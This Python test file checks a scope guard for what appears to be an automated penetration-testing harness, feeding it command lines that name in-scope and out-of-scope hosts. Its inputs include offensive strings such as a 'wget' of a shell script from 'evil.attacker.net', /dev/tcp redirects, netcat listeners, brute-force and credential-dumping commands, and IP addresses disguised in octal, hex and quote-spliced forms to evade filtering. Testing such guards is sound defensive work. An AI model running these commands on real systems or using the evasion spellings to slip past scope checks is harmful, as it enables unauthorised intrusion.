"""The argument-level scope check (`ScopeCheck.verdict` and its siblings over `exec/extract`): the destinations a
command line names in every spelling and host position."""
import pytest
from fixtures.engyaml import acme_engagement, engagement_model
from fixtures.profiles import sides
from fixtures.scope import assessed, scope_check
from fixtures.scope_verdicts import CFG
from fixtures.scope_verdicts import blocked as _blocked
from fixtures.scope_verdicts import reason as _reason
from fixtures.scope_verdicts import refusal as _refusal

from magi.exec.extract import destinations
from magi.exec.extract.tables import Reader
from magi.exec.pipelines import RESOLVERS
from magi.exec.scope import ScopeCheck


def test_scope_check_targets():
    sc = ScopeCheck.from_engagement(acme_engagement(), *sides("client"), CFG["pods"])
    assert sc is not None
    ok = ["nmap -sV -p- 10.10.0.7 -oA /workspace/recon/10.10.0.7", "curl -sk https://portal.acme.test/app/login",
          "ffuf -u http://api.acme.test/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt",
          "nc -lvnp 4444", "python3 -m http.server 8000 --bind 0.0.0.0", "cat README.md notes.txt", "ping -c1 10.20.0.5",
          "nmap -sn 10.10.0.0/25", "smbclient -L //www.acme-partner.test -N", "curl http://127.0.0.1:8080/health",
          "pip install impacket==0.12.0", "git log --oneline -n 1.2"]
    for c in ok:
        assert sc.verdict(c) is None, c
    bad = {"nmap -p 80 10.10.1.7": ("10.10.1.7", False),
           "curl http://10.10.0.250/": ("10.10.0.250", True),
           "curl https://legacy.acme.test/": ("legacy.acme.test", True),
           "dig +short www.google.com": ("www.google.com", False),
           "nmap -sn 10.10.0.0/24": ("10.10.0.0/24", True),             # it holds the excluded 10.10.0.250
           "nmap -sn 10.10.0.0/16": ("10.10.0.0/16", True),
           "wget https://evil.attacker.net/shell.sh": ("evil.attacker.net", False)}   # example.net itself is an incidental (RFC 2606) host
    for c, blocked in bad.items():
        assert _blocked(sc, c) == blocked, c


def test_scope_check_alternate_ipv4_and_ipv6():
    """inet_aton encodings normalise to the dotted quad before the in/out check; IPv6 literals are
    destinations everywhere they appear (URL brackets, tool arguments, scope.out)."""
    sc = scope_check("host 10.10.11.5", out=["host 10.10.0.250"])
    ok = ["curl http://168430341/", "nc 168430341 80", "ping -c 1 012.012.013.005", "curl http://0x0A0A0B05/",
          "curl http://10.10.11.5/", "curl http://127.1/", "nc -l 4444", "ssh root@168430341",
          "curl http://[::1]:8780/", "curl http://[::ffff:10.10.11.5]/",
          "mysql -h168430341 -u root", "redis-cli -h 10.10.11.5", "nc 10.10.11.5 99999",
          "mongosh --host 10.10.11.5", "nc -lvnp 4444"]
    bad = {"curl http://3595509255/": ("214.79.30.7", False),
           "curl http://0xD5087107/": ("213.8.113.7", False),
           "nc 3595509255 80": ("214.79.30.7", False),
           "curl http://168427770/": ("10.10.0.250", True),
           "nc 168427770 80": ("10.10.0.250", True),
           "curl http://[2001:db8::1]/": ("2001:db8::1", False),
           "nmap -6 2001:db8::1": ("2001:db8::1", False),
           "ping6 fe80::1%eth0": ("fe80::1", False),
           "curl http://[::ffff:214.79.30.7]/": ("214.79.30.7", False),
           "curl http://magi-core:8780/": ("magi-core", False),
           "mysql -h3595509255": ("214.79.30.7", False),
           "nmap -p80 3595509255": ("214.79.30.7", False),
           "nc -nv 168427770 443": ("10.10.0.250", True)}
    bad.update({"curl -s http://10.10.11.5/ ; nc 3595509255 80": ("214.79.30.7", False),
                "curl http://10.10.11.5/ && ssh 0xD5087107": ("213.8.113.7", False),
                "nmap -oN out.txt 3595509255": ("214.79.30.7", False),
                "/usr/bin/nc 3595509255 80": ("214.79.30.7", False),
                "./curl -sk http://168427770/": ("10.10.0.250", True)})
    for c in ok:
        assert sc.verdict(c) is None, c
    for c, blocked in bad.items():
        assert _blocked(sc, c) == blocked, c
    v6 = scope_check("cidr 2001:db8::/64", out=["cidr 2001:db8:ffff::/48"])
    assert v6.verdict("curl http://[2001:db8::1]/") is None
    assert _blocked(v6, "curl http://[2001:db8:ffff::1]/") == ("2001:db8:ffff::1", True)


def test_scope_check_leading_zero_octal_quads_are_destinations():
    """A quad with leading-zero parts is octal to inet_aton (010.0.0.5 is 8.0.0.5)
    and is checked as its canonical form."""
    sc = scope_check("host 10.10.11.5", out=["host 8.0.0.5"])
    ok = ["curl http://012.012.013.005/",            # 10.10.11.5, in scope, written in octal
          "curl http://0177.0.0.1/"]                 # loopback: implicit, allowed however written
    bad = {"curl http://010.0.0.5/": ("8.0.0.5", True),     # scope.out in octal
           "curl http://010.010.010.010/": ("8.8.8.8", False),          # 8.8.8.8, unknown
           "curl http://10.010.11.5/": ("10.8.11.5", False),            # one octal part is enough
           "curl http://012.012.013.007/": ("10.10.11.7", False)}
    # (a quad with a non-octal leading-zero part, e.g. 010.010.011.009, is no address to inet_aton either: the
    # resolver is asked for it as a name, test_a_quad_that_is_no_address_is_a_name_in_host_position)
    for c in ok:
        assert sc.verdict(c) is None, c
    for c, blocked in bad.items():
        assert _blocked(sc, c) == blocked, (c, _blocked(sc, c))


@pytest.mark.parametrize("inside, outside, host", [
    ("masscan 10.10.11.8-\"10.10.11.10\" -p80", "masscan 10.10.11.8-\"10.10.11.40\" -p80", "10.10.11.16/28"),
    ("masscan 10.10.11.001-10.10.11.014", "masscan 10.10.11.001-10.10.11.040", "10.10.11.16/28"),
    ("nc 0x0a.10.0x0b.5 80", "nc 0x0a.10.0x0c.5 80", "10.10.12.5"),
    ("curl -s 10.10.2821/x", "curl -s 10.10.3077/x", "10.10.12.5"),               # two octets in the last number
    ("nmap 012.10.11.0/28", "nmap 012.10.12.0/28", "10.10.12.0/28"),              # an octal part, in a network too
    ("H=0x0a0a0b05; nc $H 80", "H=0x0a0a0c05; nc $H 80", "10.10.12.5"),
    ("echo x > /dev/tcp/10.10.11.5", "echo x > /dev/tcp/10.10.12.5", "10.10.12.5"),
])
def test_an_address_or_a_range_is_read_in_every_spelling_a_tool_takes(inside, outside, host):
    """One reader (`magi.addresses.networks`) for a tool's argument, a device and a variable's value: what is in scope
    passes however it is spelled, and what is not is refused by its canonical form."""
    sc = scope_check("cidr 10.10.11.0/28")
    assert sc.verdict(inside, reader=Reader.SCRIPT, env={}) is None
    refused = _refusal(sc.verdict(outside, reader=Reader.SCRIPT, env={}))
    assert refused is not None and refused[0] == host


@pytest.mark.security
@pytest.mark.parametrize("line", [
    "exec 3<>/dev/tcp/{}/22", "echo x > /dev/udp/{}/21", "bash -c 'exec 3<>/dev/tcp/{}/25; cat <&3'",
    "exec 3<>/dev/tcp/::ffff:{}/22", "python3 -c \"open('/dev/tcp/{}/22')\"",
    "curl http://{}/22", "curl http://{}/8/x", "curl 'http://{}/24?a=b'", "curl http://u:p@{}/22",
    "curl http://{}/255.255.255.0", "U=http://{}/22; curl $U", "curl http%3A%2F%2F{}%2F22",
    "python3 -c \"import requests; requests.get('http://{}/22')\"", "hydra -l a -p b http-get://{}/8"])
def test_the_number_after_the_host_of_a_url_or_a_device_is_its_path_or_port_and_no_prefix(line):
    """The destination of `scheme://quad/N` and `/dev/tcp/quad/N` is the one address: in scope it passes, out of scope
    it is refused by that address, and a range named beside it is still a range."""
    sc = scope_check("host 10.10.11.5")
    inside, outside = line.format("10.10.11.5"), line.format("10.10.12.5")
    assert sc.verdict(inside, reader=Reader.SCRIPT, env={}) is None
    assert _refusal(sc.verdict(outside, reader=Reader.SCRIPT, env={})) == ("10.10.12.5", False)
    assert [tok for tok, _net in sc.destinations(outside)[0]] == ["10.10.12.5"]
    assert _refusal(sc.verdict(f"{inside}; nmap 10.10.12.0/24", reader=Reader.SCRIPT, env={})) == ("10.10.12.0/24", False)


@pytest.mark.security
@pytest.mark.parametrize("line", [
    "nmap '10.10.12.0/24'", "nmap 10.10.12.0/255.255.255.0", "nmap --exclude 10.10.11.5 10.10.12.0/24",
    "ip route add 10.10.12.0/24 via 10.10.11.5", "nmap -iL - <<< 10.10.12.0/24", "httpx -u 10.10.12.0/24",
    "httpx -u http://10.10.11.5,10.10.12.0/24", "hydra -l a -p b ssh://[10.10.12.0/24]/", "ncrack ssh://10.10.12.0/24",
    "ncrack ssh://10.10.12.0/24:2222", "ncrack ssh://10.10.12.0/24,cl=5", "bash -c 'sudo ncrack ssh://10.10.12.0/24'",
    "python3 -c \"import os; os.system('ncrack ssh://10.10.12.0/24')\""])
def test_a_range_a_tool_expands_is_refused_as_that_range_behind_a_scheme_too(line):
    sc = scope_check("host 10.10.11.5", "host 10.10.12.0")
    assert _refusal(sc.verdict(line, reader=Reader.SCRIPT, env={})) == ("10.10.12.0/24", False)


@pytest.mark.security
def test_a_file_reads_a_url_as_one_address_and_a_range_on_its_own_as_a_range():
    ips, names = destinations("http://10.10.12.5/22\n10.10.13.0/24\n10.10.14.5,10.10.15.0/24\n", set())
    assert ([tok for tok, _net in ips], names) == (["10.10.12.5", "10.10.13.0/24", "10.10.14.5", "10.10.15.0/24"], [])


def test_a_quad_that_is_no_address_is_a_name_in_host_position():
    """A dotted quad no encoding reads as an address is refused as an undeclared name in host position and names nothing
    elsewhere."""
    sc = scope_check("host 10.10.11.5")
    spoofed = "curl -H 'X-Forwarded-For: 999.1.1.1' http://10.10.11.5/"
    for line, host in (("nc 999.1.1.1 80", "999.1.1.1"), ("curl http://1.2.3.256/x", "1.2.3.256"),
                       ("ssh root@300.300.300.300", "300.300.300.300"), ("curl http://010.010.011.009/", "010.010.011.009"),
                       ("echo x > /dev/tcp/999.1.1.1/80", "999.1.1.1"), ("exec 3<>/dev/udp/256.0.0.1/53", "256.0.0.1"),
                       ("echo x > /dev/tcp/999.1.1.1", "999.1.1.1"),
                       ("nc 10.10.11.5 80 && cat < /dev/tcp/999.1.1.1/80", "999.1.1.1"),
                       (f"{spoofed}; echo x > /dev/tcp/999.1.1.1/80", "999.1.1.1"),
                       ("curl -A 'probe/999.1.1.1' http://10.10.11.5/; nc 999.1.1.1 80", "999.1.1.1"),
                       ("echo x > /dev/tcp/010.0.0.9/80", "8.0.0.9"), ("nc 10.9.9.9 80; echo x > /dev/tcp/999.1.1.1/80", "10.9.9.9")):
        assert _blocked(sc, line) == (host, False), (line, _blocked(sc, line))
    for line, host in (("H=999.1.1.1; nc $H 80", "999.1.1.1"), ("H=010.0.0.9; nc $H 80", "8.0.0.9"),
                       ("H=999.1.1.1/24; nmap $H", "999.1.1.1")):
        assert _refusal(sc.verdict(line, reader=Reader.SCRIPT, env={})) == (host, False), line
    for line in ("echo 999.1.1.1 >> notes.md", "pip install acme==1.2.3.999", "echo x > /dev/tcp/10.10.11.5/80",
                 "grep -c 300.300.300.300 scan.txt", spoofed, "nmap -p 1.2.3.999 10.10.11.5"):
        assert sc.verdict(line) is None, line


def _probe_check(rules: list[dict] | None = None) -> ScopeCheck:
    """10.10.0.0/16 and acme.htb in scope, 10.10.5.0/24, 10.10.0.250 and legacy.acme.htb out."""
    return scope_check("cidr 10.10.0.0/16", "domain acme.htb",
                       out=["cidr 10.10.5.0/24", "host 10.10.0.250", "host legacy.acme.htb"],
                       rules=None if rules is None else {"scope_rules": rules})


def test_a_range_that_holds_an_exclusion_is_refused_for_it():
    """A range holding an excluded or operator-denied address is refused as explicitly as that exclusion,
    naming the part it holds; `classify` reads a range the same way."""
    rules: list[dict] = []
    sc = _probe_check(rules)
    for cmd, tok, parts in (("nmap 10.10.0.248/29", "10.10.0.248/29", ("10.10.0.250",)),
                            ("nmap 10.10.0.0/255.255.0.0", "10.10.0.0/16", ("10.10.5.0/24", "10.10.0.250")),
                            ("masscan 10.10.0.0/16 -p80", "10.10.0.0/16", ("10.10.5.0/24", "10.10.0.250"))):
        v = sc.verdict(cmd)
        assert v is not None and (v.host, v.explicit) == (tok, True), (cmd, v)
        assert all(p in v.reason for p in parts), (cmd, v.reason)
    assert _blocked(sc, "nmap -sn 10.10.5.128/25") == ("10.10.5.128/25", True)        # inside the excluded network
    for ok in ("nmap 10.10.0.0/25", "nmap 10.10.0.0/30", "nmap 10.10.4.0/255.255.255.0"):
        assert sc.verdict(ok) is None, ok
    assert (sc.classify("10.10.0.0/24"), sc.classify("10.10.0.0/25")) == ("excluded", "in")
    rules.append({"host": "10.10.1.0/28", "action": "deny"})
    v = sc.verdict("nmap -sV 10.10.1.0/24")
    assert v is not None and v.explicit and "holds 10.10.1.0/28" in v.reason and "denied by the operator" in v.reason
    assert _blocked(sc, "nmap 10.10.1.5") == ("10.10.1.5", True)
    assert sc.verdict("nmap 10.10.1.128/25") is None and sc.classify("10.10.1.0/24") == "excluded"


def test_an_ipv6_network_in_host_position_is_a_destination_as_that_network():
    """It is decided as the whole network: refused when it holds an exclusion or a link-local address."""
    sc = scope_check("cidr 2001:db8:a::/48", out=["cidr 2001:db8:a:bad::/64"])
    for cmd in ("nmap -6 -sn 2001:db8:a:1::/64", "ip -6 route add 2001:db8:a::/56 via 2001:db8:a::1"):
        assert sc.verdict(cmd) is None, cmd
    for cmd, refused in (("nmap -6 -sn 2001:db8:b::/48", ("2001:db8:b::/48", False, False)),
                         ("nmap -6 2001:db8:a::/48", ("2001:db8:a::/48", True, False)),
                         ("ip -6 route add ::/0 via 2001:db8:a::1", ("::/0", True, False)),
                         ("nmap -6 -sn fe80::/64", ("fe80::/64", False, True)),
                         ("ip addr add fe80::5/64 dev eth0", ("fe80::/64", False, True))):
        v = sc.verdict(cmd)
        assert v is not None and (v.host, v.explicit, v.link_local) == refused, (cmd, v)
    for cmd, refused in (("N=2001:db8:a:b00::/56; nmap -6 $N", ("2001:db8:a:b00::/56", True, False)),
                         ("N=fe80::/64; nmap -6 -sn $N", ("fe80::/64", False, True))):
        v = sc.verdict(cmd, reader=Reader.SCRIPT, env={})
        assert v is not None and (v.host, v.explicit, v.link_local) == refused, (cmd, v)
    assert sc.verdict("N=2001:db8:a:1::/64; nmap -6 $N", reader=Reader.SCRIPT, env={}) is None


def test_a_host_positions_ipv6_text_is_read_as_every_comparison_reads_it():
    """`magi.addresses.network` reads it: a network inside `::ffff:0:0/96` is its IPv4 network and a zone is
    dropped, so an exact scope.in entry declares the address on every interface."""
    sc = scope_check("cidr 198.51.100.0/28", out=["host 198.51.100.9"])
    for cmd, host in (("nmap -sn ::ffff:198.51.100.0/124", "198.51.100.0/28"), ("nmap -6 -sn ::ffff:0:0/96", "0.0.0.0/0")):
        assert _blocked(sc, cmd) == (host, True), (cmd, sc.verdict(cmd))
    traced = sc.verdict("N=::ffff:198.51.100.0/124; nmap -sn $N", reader=Reader.SCRIPT, env={})
    assert _refusal(traced) == ("198.51.100.0/28", True)
    assert sc.verdict("nmap -sn ::ffff:198.51.100.0/125") is None
    zoned = scope_check("host fe80::1")
    assert zoned.verdict("nc fe80::1%eth-data 80") is None
    v = zoned.verdict("ping6 -c1 fe80::2%eth-data")
    assert v is not None and (v.host, v.explicit, v.link_local) == ("fe80::2", False, True)


def test_ranges_wildcards_and_octet_lists_are_read_as_the_networks_they_reach():
    """Ranges, octet lists, wildcards and `fping -g` pairs are the networks they reach;
    past `RANGE_NETS_MAX` networks they are read as the span from first to last address."""
    acme = ScopeCheck.from_engagement(acme_engagement(), *sides("client"), CFG["pods"])
    assert acme is not None
    sc = _probe_check()
    for check, cmd, blocked in ((acme, "nmap 10.10.0.249-251", ("10.10.0.250/31", True)),
                                (acme, "masscan 10.10.0.0-10.10.0.255 -p80", ("10.10.0.0/24", True)),
                                (acme, "nmap 10.10.5.*", ("10.10.5.0/24", False)),
                                (sc, "nmap 10.0-255.0.1", ("10.0.0.1", False)),
                                (sc, "nmap 8.8.8.*", ("8.8.8.0/24", False)),
                                (sc, "nmap 10.10.0.1,250", ("10.10.0.250", True)),
                                (sc, "nmap 10.10.4-5.1", ("10.10.5.1", True)),
                                (sc, "nmap 10.10.0-255.1", ("10.10.5.1", True)),
                                (sc, "masscan 10.10.0.249-10.10.0.251 -p80", ("10.10.0.250/31", True)),
                                (sc, "fping -g 10.10.0.240 10.10.0.255", ("10.10.0.240/28", True)),
                                (sc, "fping -ag 10.10.0.0/24", ("10.10.0.0/24", True)),
                                (sc, "nbtscan 10.10.0.240-255", ("10.10.0.240/28", True))):
        assert _blocked(check, cmd) == blocked, (cmd, check.verdict(cmd))
    assert "10.10.0.250" in (_reason(acme, "nmap 10.10.0.249-251") or "")
    assert len(sc.verdict("nmap 10.0-255.0.1").undeclared) == 255          # type: ignore[union-attr]
    spanned = sc.verdict("nmap 10.10.0-255.1-2")                           # 512 networks: the span 10.10.0.1-10.10.255.2
    assert spanned is not None and spanned.explicit, spanned
    for ok in ("nmap 10.10.0.0-10.10.0.100", "nmap 10.10.0.1-10", "nmap 10.10.0-4.1", "fping -g 10.10.0.1 10.10.0.20",
               "nbtscan 10.10.0.1-20", "masscan 10.10.0.0-10.10.0.100 -p80", "nmap 10.10.0.1-249,251-254"):
        assert sc.verdict(ok) is None, ok
    assert acme.verdict("nmap 10.10.0.0-10.10.0.100") is None and acme.verdict("nmap 10.10.0.1-10") is None


def test_every_address_a_range_operand_spells_is_a_contact_its_end_included():
    """The end of a first-to-last range a tool takes is a contact too, never a mere mention. Printed or in a URL's
    path or query the range is a mention, and a name with a `-` is one name."""
    sc = scope_check("cidr 198.51.100.8/31", "domain my-host.test")
    for cmd in ("masscan 198.51.100.8-198.51.100.10 -p80", "nmap 198.51.100.8-198.51.100.10",
                "masscan 198.51.100.9-198.51.100.10 -p80", "nmap 198.51.100.8-10", "fping -g 198.51.100.8 198.51.100.10"):
        v = sc.verdict(cmd, reader=Reader.EXEC, env={})
        assert _refusal(v) == ("198.51.100.10", False), (cmd, v)
    out = scope_check("cidr 198.51.100.8/31", out=["host 198.51.100.10"])
    v = out.verdict("masscan 198.51.100.8-198.51.100.10 -p80", reader=Reader.EXEC, env={})
    assert _refusal(v) == ("198.51.100.10", True), v
    echo = "echo 198.51.100.8-198.51.100.10"
    assert sc.verdict(echo, reader=Reader.EXEC, env={}) is None
    for echoed in (assessed(sc, echo, reader=Reader.SCRIPT, env={}), assessed(out, echo, reader=Reader.EXEC, env={})):
        assert echoed.verdict() is None and "198.51.100.10" in echoed.note()
    assert _refusal(out.verdict(echo, reader=Reader.SCRIPT, env={})) == ("198.51.100.10", True)
    assert sc.verdict("curl http://my-host.test/", reader=Reader.EXEC, env={}) is None
    v = sc.verdict("curl http://other-host.test/", reader=Reader.EXEC, env={})
    assert _refusal(v) == ("other-host.test", False), v
    for cmd in ('curl "https://my-host.test/api?filters=active,198.51.100.8-198.51.100.10"',
                'curl "https://my-host.test/api/a,198.51.100.8-198.51.100.10/x"',
                'curl "https://my-host.test/api?filters=active,198.51.100.10"'):
        queried = assessed(sc, cmd, reader=Reader.EXEC, env={})
        assert queried.verdict() is None and "198.51.100.10" in queried.note(), (cmd, queried.verdict())
    listed = scope_check("cidr 110.0.0.8/31").verdict("masscan 10.0.0.8-10.0.0.9,110.0.0.8/31 -p80", reader=Reader.EXEC, env={})
    assert _refusal(listed) == ("10.0.0.8/31", False), listed


def test_a_tool_told_to_pick_random_targets_is_refused_under_every_scope():
    """`nmap -iR` and masscan's, in any spelling, name no target that could be in scope; a mention of them passes."""
    acme = ScopeCheck.from_engagement(acme_engagement(), *sides("client"), CFG["pods"])
    assert acme is not None
    for cmd, tool in (("nmap -iR 100", "nmap -iR"), ("nmap -sS -iR100 -p 80", "nmap -iR"), ("nmap --iR 5", "nmap -iR"),
                      ('nmap "-i"R 100', "nmap -iR"), ('nmap -i"R"100', "nmap -iR"), ("nmap -iR=5", "nmap -iR"),
                      ("sudo masscan -iR 10 -p80", "masscan -iR")):
        v = acme.verdict(cmd)
        assert v is not None and (v.host, v.kind) == (tool, "random"), cmd
        assert assessed(acme, cmd).contacts, cmd
    assert acme.verdict("echo nmap -iR 100 >> notes.md", reader=Reader.SCRIPT) is None
    assert acme.verdict("nmap -iL hosts.txt") is None


def test_quotes_and_escapes_in_a_tools_host_position_name_the_host_they_spell():
    """A host is read as the shell reads it, quotes, escapes, `$'…'` and NUL bytes included, in host positions and host
    options."""
    acme = ScopeCheck.from_engagement(acme_engagement(), *sides("client"), CFG["pods"])
    assert acme is not None
    for cmd in ("nc 10.10.0.2''50 80", 'nc "10.10.0.2"50 80', "ping 10.10.0.2\\50", "nc $'10.10.0.25\\x30' 80",
                'nc "1684"27770 80', "nc 10.10.0.2\x0050 80", "bash -c 'nc 10.10.0.2\"5\"0 80'",
                "curl -x 1684''27770:80 http://portal.acme.test/", "curl -x1684''27770:80 http://portal.acme.test/",
                "curl --proxy=1684''27770:80 http://portal.acme.test/", "curl \"-x\"1684''27770:80 http://portal.acme.test/",
                "bash -c \"curl -x 1684''27770:80 http://portal.acme.test/\"", "dig @\"10.10.0.2\"50 acme.test"):
        assert _blocked(acme, cmd) == ("10.10.0.250", True), (cmd, acme.verdict(cmd))
    assert acme.verdict("nc '10.10.0.5' 80") is None and acme.verdict("nc 10.10.0.''5 80") is None
    assert acme.verdict("curl -x 1684''27717:80 http://portal.acme.test/") is None      # 10.10.0.5, in scope
    sc = _probe_check()
    for cmd, blocked in (("nc 8.8'.'8.8 80", ("8.8.8.8", False)), ("ssh root@8.8''.8.8", ("8.8.8.8", False)),
                         ("nc legacy.acme''.htb 80", ("legacy.acme.htb", True)),
                         ("nc legacy.acme\\.htb 80", ("legacy.acme.htb", True)),
                         ('ssh root@"legacy.acme".htb', ("legacy.acme.htb", True)),
                         ("nc ev''il.top 80", ("evil.top", False)), ("ssh u@\\e\\v\\i\\l 22", ("evil", False)),
                         ("impacket-secretsdump 'acme/u:p@'dbhost", ("dbhost", False)),
                         ("curl -x db''host:3128 http://10.10.0.5/", ("dbhost", False)),
                         ("ssh -J \"db\"host u@10.10.0.5", ("dbhost", False))):
        assert _blocked(sc, cmd) == blocked, (cmd, sc.verdict(cmd))


def test_quote_removal_reads_a_host_positions_own_word_and_names_nothing_else():
    """Quotes are removed only to read a host position or a spliced address or dotted name, so sed, grep and string
    literals name nothing, and a single-label name comes from a host position alone."""
    acme = ScopeCheck.from_engagement(acme_engagement(), *sides("client"), CFG["pods"])
    assert acme is not None
    for ok in (r"curl -s https://portal.acme.test/x | sed -n 's/^data: //p'",
               r"curl -s http://portal.acme.test/r -o r.html; grep -oE '<t[dh][^>]*>' r.html | sed 's/<[^>]*>//g'",
               r"""curl -s -o /dev/null -w '%{http_code}\n' http://portal.acme.test/; echo "\\n"; printf 'a\nb'""",
               r"""python3 -c "h=open('f').read().replace('\\\\n','\n')
print(h)" """,
               r"""php -r 'echo "x\\n";' """,
               r"""for u in / /static/app.js; do code=$(curl -sk -o p_$(echo $u|tr '/' '_').html -w '%{http_code}' https://portal.acme.test$u); echo "$u $code"; done""",
               r"""ssh root@10.10.0.7 'curl -s http://127.0.0.1/ | grep -vE "sleep 10|curl -s http"' """,
               r"""ssh root@10.10.0.7 'curl -s --data-binary $'"'"'\x01\x01\x00'"'"' http://127.0.0.1:631/' """):
        assert acme.verdict(ok, reader=Reader.SCRIPT, env={}) is None, (ok, acme.verdict(ok, reader=Reader.SCRIPT, env={}))
    assert acme.verdict('P = "a"\nprint(P + "\\\\x:443/")\n', reader=Reader.PROGRAM) is None
    for spliced in ("""echo "ev"''il""",):
        assert acme.verdict(spliced, reader=Reader.SCRIPT, env={}) is None, spliced      # no single label from text a quote splices
    v = acme.verdict("""curl -s "http://db"''host/""", reader=Reader.SCRIPT, env={})   # a URL's host is a host position: bash
    assert v is not None and (v.host, v.explicit) == ("""db"''host""", False)   # runs `curl -s http://dbhost/`


def test_unc_hosts_target_specs_and_absolute_names_are_the_hosts_they_name():
    """UNC paths and impacket target specs name destinations, and a trailing dot or case never hides a name."""
    acme = ScopeCheck.from_engagement(acme_engagement(), *sides("client"), CFG["pods"])
    assert acme is not None
    for cmd, blocked in (("smbclient //10.10.0.250/c$ -N", ("10.10.0.250", True)),
                         ("smbclient //legacy.acme.test./c$", ("legacy.acme.test", True))):
        assert _blocked(acme, cmd) == blocked, cmd
    sc = _probe_check()
    for cmd, blocked in (("ssh root@legacy.acme.htb.", ("legacy.acme.htb", True)),
                         ("impacket-secretsdump a@legacy.acme.htb.", ("legacy.acme.htb", True)),
                         ("secretsdump.py -k -no-pass acme.htb/admin@legacy.acme.htb", ("legacy.acme.htb", True)),
                         ("psexec.py 'acme/admin:P@ss@dc01' whoami", ("dc01", False)),
                         ("ssh root@evil.com.", ("evil.com", False)), ("ssh root@LEGACY.Acme.HTB", ("legacy.acme.htb", True)),
                         ("smbclient //legacy.acme.htb./c$", ("legacy.acme.htb", True)),
                         ("smbclient -L //legacy.acme.htb -N", ("legacy.acme.htb", True)),
                         ("smbclient '\\\\legacy.acme.htb\\c$' -N", ("legacy.acme.htb", True)),
                         ("smbclient \\\\\\\\fileserv\\\\c$ -N", ("fileserv", False)),
                         ("smbmap -H evil.top -u guest", ("evil.top", False))):
        assert _blocked(sc, cmd) == blocked, (cmd, sc.verdict(cmd))
    for ok in ("smbclient //www.acme.htb/c$ -N", "secretsdump.py 'acme/admin:P@ss@dc01.acme.htb'",
               "ssh root@www.acme.htb.", "secretsdump.py -sam sam.save -system system.save LOCAL"):
        assert sc.verdict(ok) is None, ok
    assert _blocked(sc, "cp //legacy.acme.htb/c$/x .") == ("legacy.acme.htb", True)
    assert sc.verdict("cp //fileserv/c$/x . && sed 's/x//g' f") is None
    assert sc.verdict("FS=dc01.acme.htb; smbclient //$FS/c$ -N", reader=Reader.SCRIPT, env={}) is None
    assert sc.classify("LEGACY.acme.htb.") == "excluded"
    dotted = scope_check("host Box.HTB", "url https://WWW.Acme-Partner.test./x", out=["host Legacy.Box.HTB"])
    for ok in ("nc box.htb 80", "ssh root@BOX.htb.", "curl http://www.acme-partner.test/"):
        assert dotted.verdict(ok) is None, ok
    assert _blocked(dotted, "nc legacy.box.htb 80") == ("legacy.box.htb", True)


@pytest.mark.parametrize("command", [
    "sleep 3600000", "nmap -p 1-65535 10.10.11.5", "kill 123456",
    "ls -la 12:34:56", "echo aa:bb:cc:dd:ee:ff", "g++ a::b",
    "timeout 3600 nc -l 4444", "cut -d: -f1 /etc/passwd", "date -d @1700000000",
    "nmap -p 3595509255 --exclude 10.10.11.5",
    "curl http://10.10.1.1/; echo 1700000000", "nc 10.10.1.1 80; kill 123456789",
    'curl -H "" http://10.10.1.1/', 'nc "" 80', "ssh -o '' 10.10.11.5", "curl -s -;ls",
    "nmap --version | head -1", "nmap -p | head", "nmap --script-help smb-vuln* | head",
    "nc -h 2>&1 | head -3", "ssh -V; nmap -V && curl -V"])
def test_scope_check_no_false_positives_from_bare_numbers(command):
    """Ports, durations, sizes, PIDs and colon-shaped tokens are not destinations, and neither is the command after
    the pipe of a tool's help or version: an option never takes a shell separator as its value."""
    sc = scope_check("cidr 10.10.0.0/16")
    assert sc.verdict(command) is None and sc.verdict(command, reader=Reader.SCRIPT) is None


def test_scope_check_extras_and_passive_types():
    lab = engagement_model("lab", "l", scope={"in": [{"kind": "host", "value": "10.10.11.5"}]},
                           pod={"extra_allow": ["203.0.113.9", "*.myvps.test"]})
    sc = ScopeCheck.from_engagement(lab, *sides("lab"), CFG["pods"])
    assert sc is not None
    assert sc.verdict("apt-get install -y foo && curl https://deb.debian.org/") is None       # lab egress extras: package mirrors
    assert sc.verdict("curl http://203.0.113.9:8000/x && nc c2.myvps.test 443") is None
    assert sc.verdict("curl https://pypi.org/simple/") is None
    assert _blocked(sc, "curl https://registry.npmjs.org/") == ("registry.npmjs.org", False)  # registries are no extra of a lab's
    osint = engagement_model("osint", "o", scope={"in": [{"kind": "domain", "value": "acme.example"}]})
    assert ScopeCheck.from_engagement(osint, *sides("osint"), CFG["pods"]) is None


@pytest.mark.parametrize("etype", ["client", "bugbounty"])
def test_the_shipped_external_profiles_reach_the_recon_sources_and_a_lab_does_not(etype):
    """Under the shipped harness.default.yaml a client or bug bounty check passes the recon lookups, RDAP servers
    and pinned resolvers (`pipelines.RESOLVERS`); a lab's check takes none of them."""
    from fixtures.engyaml import load_yaml
    from fixtures.frozen import DEFAULT_HARNESS
    pods = load_yaml(DEFAULT_HARNESS)["pods"]
    scope = {"in": [{"kind": "domain", "value": "*.acme.example"}]}
    sc = ScopeCheck.from_engagement(engagement_model(etype, "e", scope=scope), *sides(etype), pods)
    assert sc is not None
    for command in ("curl -s 'https://crt.sh/?q=%25.acme.example&output=json'", "curl -s https://rdap.org/domain/acme.example",
                    "whois -h whois.radb.net -- '-i origin AS64496'",
                    "curl -s 'https://stat.ripe.net/data/announced-prefixes/data.json?resource=AS64496'",
                    "curl -s https://rdap.db.ripe.net/ip/193.0.0.1", "curl -s https://rdap.arin.net/registry/ip/8.8.8.8",
                    *(f"dig +short @{r} NS acme.example" for r in RESOLVERS.split(","))):
        assert sc.verdict(command) is None, command
    from magi.commands.expansion import REGISTRY_HOSTS  # `scope expand` asks these same registries
    assert REGISTRY_HOSTS <= set(pods["egress_extras"]["recon_sources"])
    assert _blocked(sc, "dig +short @9.9.9.9 NS acme.example") == ("9.9.9.9", False)      # any other resolver is no recon source
    lab = ScopeCheck.from_engagement(engagement_model("lab", "l", scope={"in": [{"kind": "host", "value": "10.10.11.5"}]}),
                                     *sides("lab"), pods)
    assert lab is not None and _blocked(lab, "curl -s https://crt.sh/?q=x") == ("crt.sh", False)


def test_scope_check_single_label_hosts_dev_tcp_and_ip_route():
    """Single-label names in host position, /dev/tcp|udp redirects, `ip route` gateways and colon-joined encoded
    addresses are destinations; ports, sizes and durations are not."""
    sc = scope_check("host 10.10.11.5", "host example.com", out=["host 10.10.0.250"])
    # every case: command -> the destination the verdict must name (None = allowed)
    cases = [
        # single-label hosts in tool host position (the worker hub / infra names are dotless)
        ("nc magi-core 8780", "magi-core"),
        ("ssh root@targetbox", "targetbox"),
        ("ping -c1 gateway", "gateway"),
        ("ping -H gateway", "gateway"),
        ("ping -3 gateway", "gateway"),
        ("redis-cli -4 -h gateway", "gateway"),
